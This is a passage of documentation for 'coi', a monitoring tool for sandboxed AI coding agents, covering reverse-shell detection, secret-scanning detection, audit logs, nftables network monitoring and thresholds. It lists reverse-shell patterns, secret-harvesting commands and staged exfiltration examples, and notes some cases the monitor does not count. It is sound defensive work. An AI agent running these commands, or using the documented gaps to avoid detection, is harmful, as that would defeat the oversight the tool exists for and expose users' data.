`EXEC:` or `SYSTEM:` counts only when that whole command line names `socat` or
has a socat address such as `tcp:host:port`. A plain `socat` command whose
network addresses are all the container's own loopback is local tooling, not a
reverse shell, so it raises no reverse-shell alert. An `EXEC:` or `SYSTEM:`
address always alerts, also on loopback, and a `socat` command with a network
indicator that the check does not recognize as loopback-only still alerts.

Everyday agent commands that merely *resemble* these patterns are not flagged,
for example:

- pattern text in another program's arguments: a search
  (`grep -rn "bash -i" docs/`, `rg fsockopen src/`, `rg "socat.*exec:" docs/`,
  `grep -rn /dev/tcp/ docs`), a commit message
  (`git commit -m "detect nc -e"`), an agent prompt, or the arguments of a
  script (`perl tools/scan.pl --pattern fsockopen`);
- pattern text other than `/dev/tcp/` and `/dev/udp/` (see above) in a shell
  payload's comment or here-document body, e.g. a `cat > notes.md <<EOF` whose
  body has a `bash -i` line, or `# note: bash -i`;
- installing a tool (`apt-get install socat`);
- waiting for a local service, e.g.
  `until (echo > /dev/tcp/localhost/5432) 2>/dev/null; do sleep 1; done`;
- a plain `socat` that only reaches the container's own loopback, such as a probe
  of a local service (`socat - tcp:127.0.0.1:5432`);
- `rsync -e ssh`, `ssh -i key host`, `./setup.sh -i`, `perl -MIO::File`;
- writing a Kubernetes manifest whose probes contain `exec:` and `tcpSocket:`.

This scope applies to the reverse-shell check only. The
[suspicious process execution](#process-level-threats) check has its own
patterns: the compiled-in and GTFOBins ones match anywhere in the command line
of the program they name (`python3 tools/scan.py --pattern socket.socket` is
HIGH there), and a Sigma rule can match text in the command line of any
program.

`reverse_shell_one_liners` controls the severity of the one-liner class:

| Value | Behavior |
|-------|----------|
| `"critical"` (default) | CRITICAL — auto-kills (pauses a container the check sees as persistent) when `auto_kill_on_critical` is on |
| `"warn"` | WARNING — logged and audited, never kills or pauses |
| `"off"` | Not reported at all |

```toml
[monitoring]
auto_kill_on_critical = true
reverse_shell_one_liners = "warn"   # audit interpreter one-liners instead of killing
```

This is useful when you already enforce a network allowlist (`[network] mode =
"allowlist"`): a reverse shell then has nowhere to connect, so you can downgrade
the noisy one-liner class to `warn` while keeping the unambiguous patterns at
CRITICAL — rather than turning `auto_kill_on_critical` off entirely. A downgrade
never affects the unambiguous class: a one-liner that *also* contains an
unambiguous indicator (e.g. `python3 -c '...socket.socket()...'`) stays CRITICAL.

## Configuration

Full configuration options for `~/.coi/config.toml`:

```toml
[monitoring]
enabled = true                    # Enable security monitoring
poll_interval_sec = 2             # How often to check (seconds)
auto_pause_on_high = true         # Pause container on HIGH threats
auto_kill_on_critical = true      # Kill container on CRITICAL threats (pause a container the check sees as persistent)
forensics_on_kill = false         # Keep a *-forensics-* copy before an auto-kill (opt-in)
reverse_shell_one_liners = "critical"  # python -c/perl -e/ruby -e/php -r class: "critical" | "warn" | "off"

# File I/O thresholds (not checked while a session's monitor starts up: until one
# interval stays under the thresholds, at most 30 seconds)
file_read_threshold_mb = 50       # Alert if >50MB read in one cycle
file_read_rate_mb_per_sec = 10    # Alert if reading >10MB/sec sustained (0 = unset, not off)

# Fork-bomb thresholds (CRITICAL)
process_count_threshold = 0       # Alert if the container runs more than this many processes (off by default; 0 does not cancel a value from a lower-priority config)
process_spawn_rate_threshold = 0  # Alert if the process count grows by more than this from one poll to the next (0 = off; the first poll only sets the baseline)

# Audit log retention
audit_log_retention_days = 30     # Days to keep audit log day files; a day file is deleted once its whole day is older (0 = keep everything)

# Firewall-rejected connection attempts (restricted, allowlist and none mode)
rejected_burst_threshold = 10     # Distinct rejected destinations that make a HIGH (one alone: WARNING)
rejected_burst_window_sec = 60    # Window for rejected_burst_threshold (seconds)

# Decoy credential files planted in the code user's home (needs enabled = true)
canary_files = false              # Plant decoy credential files (true in the hardened profile)
canary_paths = ["password.txt", ".aws/credentials.bak", ".ssh/id_rsa_prod"]  # Decoys to plant, relative to the home; replaces the built-in set ([] = plant none). Trusted scope only

[monitoring.nft]
enabled = true                    # Enable nftables network monitoring
rate_limit_per_second = 100       # Normal traffic: 100 packets/second logged
dns_query_threshold = 100         # Alert if >N logged port-53 packets/min
log_dns_queries = true            # Separate DNS logging
lima_host = ""                    # Lima VM whose nft rules coi manages via limactl; leave empty for coi inside the VM
```

### Threat Deduplication

The monitoring system includes automatic threat deduplication with a 30-second window. This prevents alert spam when the same threat pattern is detected repeatedly (e.g., a script that continuously scans environment variables).

## Audit Logs & `coi audit`

Threat events are written to a structured JSON Lines audit log
(`~/.coi/audit/<container-name>.<YYYY-MM-DD>.jsonl`, one file per UTC day), next to the policy decisions coi records
when it sets up the container, and can be read with `coi audit`.
This is the forensic record of what coi decided at setup and what the monitor
detected — it persists after the container is gone (whole day files older than
`[monitoring] audit_log_retention_days` are deleted; `0` keeps everything, pruning off) and is queryable with
`jq`/`grep`.

➡️ See the dedicated [Audit Log](Audit-Log) page for the on-disk format, the full
field reference, and the `coi audit` command (dump/follow modes, event sources,
filtering, tuning).

## nftables Network Monitoring

For visibility into the IPv4 traffic the host forwards, Coi uses nftables kernel-level packet filtering:

### Setup

```bash
# Install dependencies
sudo apt install nftables libsystemd-dev

# Add user to systemd-journal group
sudo usermod -aG systemd-journal $USER
# Activate the group before the checks below: run newgrp systemd-journal and continue in the shell it opens, or log out and back in

# Allow passwordless nft commands (writes a visudo-validated /etc/sudoers.d/coi-nft)
coi health --fix

# Set [monitoring.nft] enabled = true (see Configuration below), then verify setup
coi health
```

Or use the provided setup script:

```bash
./scripts/install-nft-deps.sh
```

### How It Works

1. Coi injects nftables rules that log packet metadata to systemd-journal
2. The monitoring daemon streams logs from journald in real-time
3. Suspicious patterns trigger alerts based on destination IPs and ports
4. Flagged events are recorded to the audit log
5. Rules are automatically cleaned up when containers are killed or stopped

### Environment Scanning Detection

The environment scanning detector catches a wide range of techniques used to harvest secrets:

- **Shell commands:** `env`, `printenv`, `set`, `export`
- **Direct `/proc` access:** `grep`, `cat`, `strings`, `xxd`, `hexdump`, or `xargs` reading `/proc/*/environ`
- **Language-specific patterns:**
  - Python: `os.environ`, `os.getenv`
  - Node.js: `process.env`
  - Ruby: `ENV[]`
  - awk: `ENVIRON[]`
- **Text search for secrets:** `grep`, `sed`, or `awk` with keywords like `api`, `key`, `password`, `secret`, `token`, `credential`, `auth`

### Dropped Event Tracking

Under heavy network traffic, the event channel may fill up. The NFT monitor tracks dropped events atomically and reports via the `OnError` callback on the 1st drop and every 100th subsequent drop. The event channel buffer is sized at 1000 events to absorb traffic bursts.

### Orphan Rule Cleanup

If containers are killed without proper cleanup (e.g., force-kill, crash), nftables rules can accumulate. Coi handles this automatically:

- `coi clean --orphans` detects and removes orphaned nftables rules
- Chain existence is verified before rule operations to prevent errors
- Rules are cleaned up on all termination paths: normal exit, `coi shutdown`, `coi kill`, and security responder auto-kill

Only when `coi clean --orphans` finds stopped containers that are neither persistent nor delete-protected does it first ask to delete them. Answering `N` ends the command before the cleanup, so the orphaned rules stay (see [Container Operations → Clean Up](Container-Operations#clean-up)).

### Configuration

```toml
[monitoring.nft]
enabled = true                    # Enable nftables monitoring
rate_limit_per_second = 100       # Normal traffic: 100 packets/second logged
dns_query_threshold = 100         # Alert if >N logged port-53 packets/min
log_dns_queries = true            # Separate DNS logging
```

## Health Checks

The `coi health` command verifies monitoring prerequisites:

```text
MONITORING:
  [OK]   nftables          : nftables <version> available with sudo access
  [OK]   systemd journal   : systemd journal access available
  [OK]   libsystemd-dev    : libsystemd-dev installed
  [OK]   Monitoring config : Monitoring is properly configured
  [OK]   Audit log dir     : Audit log directory is ready
  [OK]   cgroup v2         : Cgroup v2 is available with controllers
```

The monitoring config, audit log directory and cgroup v2 checks always run. The nftables, systemd journal and libsystemd-dev rows appear only when `[monitoring.nft] enabled = true`. `coi health --verbose` adds an OPTIONAL section with DNS resolution and process monitoring checks. The nftables version depends on your host.

## Best Practices

1. **Always enable monitoring for untrusted projects** - Set `[monitoring] enabled = true` in your own config (`~/.coi/config.toml` or the file `$COI_CONFIG` points at) when working with unfamiliar codebases. A project's own `.coi/config.toml` or project profile can turn monitoring on, but neither can turn it off or weaken it: coi ignores such values from them (see [Configuration](Configuration#what-you-can-set-in-coiconfigtoml))

2. **Review audit logs after sessions** - Check `coi audit <container-name>` for any suspicious activity; once the container is deleted, read the day files in `~/.coi/audit/` (see [Audit Log](Audit-Log))

3. **Configure appropriate thresholds** - Adjust `file_read_threshold_mb` and `file_read_rate_mb_per_sec` based on your project's normal behavior (large codebases may need higher thresholds); 0 does not turn either check off, it counts as unset, and the start-up burst of a `coi shell` or `coi run --prompt` that starts the container's monitor is not checked until the window closes, at most 30 seconds (see [Filesystem Threats](#filesystem-threats))

4. **Use network isolation together** - Combine monitoring with [Network Isolation](Network-Isolation) for defense-in-depth

5. **Do not disable auto_pause without good reason** - It is your last line of defense against active threats

6. **Investigate before unfreezing** - When a container is paused, check `coi audit <container-name>` before using `coi unfreeze`

## Example: Detecting Data Exfiltration

The monitoring system can detect both read-based and write-based exfiltration attempts. Which reads and writes are counted depends on the disk they reach (see the note under [Filesystem Threats](#filesystem-threats)).

**Read-based exfiltration** (agent reads sensitive files):
```bash
# Agent tries to read all source files
find . -name "*.py" -exec cat {} \;
# → Triggers HIGH threat if total read exceeds threshold
```

This counts only reads that reach a block device. With a workspace shared over virtiofs (the default macOS setup), reading workspace files is not block I/O, so this read is not counted and raises no threat.

**Write-based exfiltration** (agent packages data for transfer):
```bash
# Agent creates archive for exfiltration
tar -czf /tmp/data.tar.gz /workspace
# → Triggers HIGH threat when write exceeds threshold
```

The archive is written to `/tmp`. That write is counted only where all block I/O of the container counts, and only while `/tmp` is disk-backed (the default; `[limits.disk] tmpfs_size` makes it RAM-backed). So with a workspace shared over virtiofs (the default macOS setup) this write is counted, and the command can be detected as a large write. Where the workspace has its own disk, only that disk's I/O counts, so the write to `/tmp` is not counted, but tar's read of `/workspace` is counted for data read from the disk, and the command can be detected as a large read instead.

Both patterns are detected when the relevant I/O is counted and passes the threshold, and can automatically pause the container before the data leaves.

## Limitations

- **Process monitoring requires cgroups v2** - Most modern Linux distributions use cgroupsv2 by default
- **nftables monitoring requires root (via sudo)** - Passwordless sudo is configured for specific nft commands only
- **macOS/Colima** - Coi runs inside a Linux VM, where it is a Linux build and both monitors can run with the same requirements as on Linux. A macOS build of coi cannot run nftables monitoring (see [nftables Monitoring Internals - macOS / Lima Support](nftables-Monitoring-Internals#macos--lima-support))
- **Disk space monitoring** - Measures the filesystem that holds `/tmp`. By default `/tmp` is on the container's root filesystem, so the percentage is that filesystem's, not the space `/tmp` uses (see [Resource and Time Limits - `/tmp` Sizing](Resource-and-Time-Limits#tmp-sizing-tmpfs_size))
- **NFT monitoring errors route through OnError callback** - Errors are written to `~/.coi/logs/<container>.stderr.log` to avoid corrupting the TUI; review them with `coi logs <container>`

## Troubleshooting

### "nftables not found (required for NFT monitoring)"

```bash
sudo apt install nftables
sudo systemctl enable --now nftables
```

### "No access to kernel logs (add user to systemd-journal group)"

```bash
sudo usermod -aG systemd-journal $USER
# Activate the group: run newgrp systemd-journal, or log out and back in
```

### "Security monitoring is disabled"

Add to `~/.coi/config.toml`:

```toml
[monitoring]
enabled = true
```

See the configuration section above for how to enable monitoring.

### Container paused unexpectedly

1. Check the audit log:
   ```bash
   coi audit <name>
   ```

2. Look for HIGH-level threats that triggered the pause, and for a persistent container also CRITICAL-level threats

3. If it is a false positive (e.g., legitimate large file operation), you can:

   - Increase the threshold in config
   - Unfreeze the container: `coi unfreeze <name>`

### NFT rules not cleaned up

NFT monitoring rules are automatically cleaned up when containers are:

- Killed via `coi kill`
- Stopped via `coi shutdown`
- Auto-killed by the security responder

If rules persist after container deletion, run:
```bash
coi clean --orphans
```

Only when `coi clean --orphans` finds stopped containers that are neither persistent nor delete-protected does it first ask to delete them. Answering `N` ends the command before the cleanup, so the orphaned rules stay (see [Container Operations → Clean Up](Container-Operations#clean-up)).

## See Also

- [nftables Monitoring Internals](nftables-Monitoring-Internals) - Technical deep-dive: LOG-rule layout, kernel log format, detection pipeline, and threat model
- [Audit Log](Audit-Log) - On-disk audit log format, field reference, and the `coi audit` command
- [Session Logs](Session-Logs) - Coi operational logs (`coi logs`)
- [Security Best Practices](Security-Best-Practices) - Recommended configuration for different threat levels
- [Network Isolation](Network-Isolation) - Network-layer threat filtering
- [Troubleshooting](Troubleshooting) - Diagnosing false positives and monitoring issues
- [Configuration](Configuration) - Enabling and tuning the monitoring system
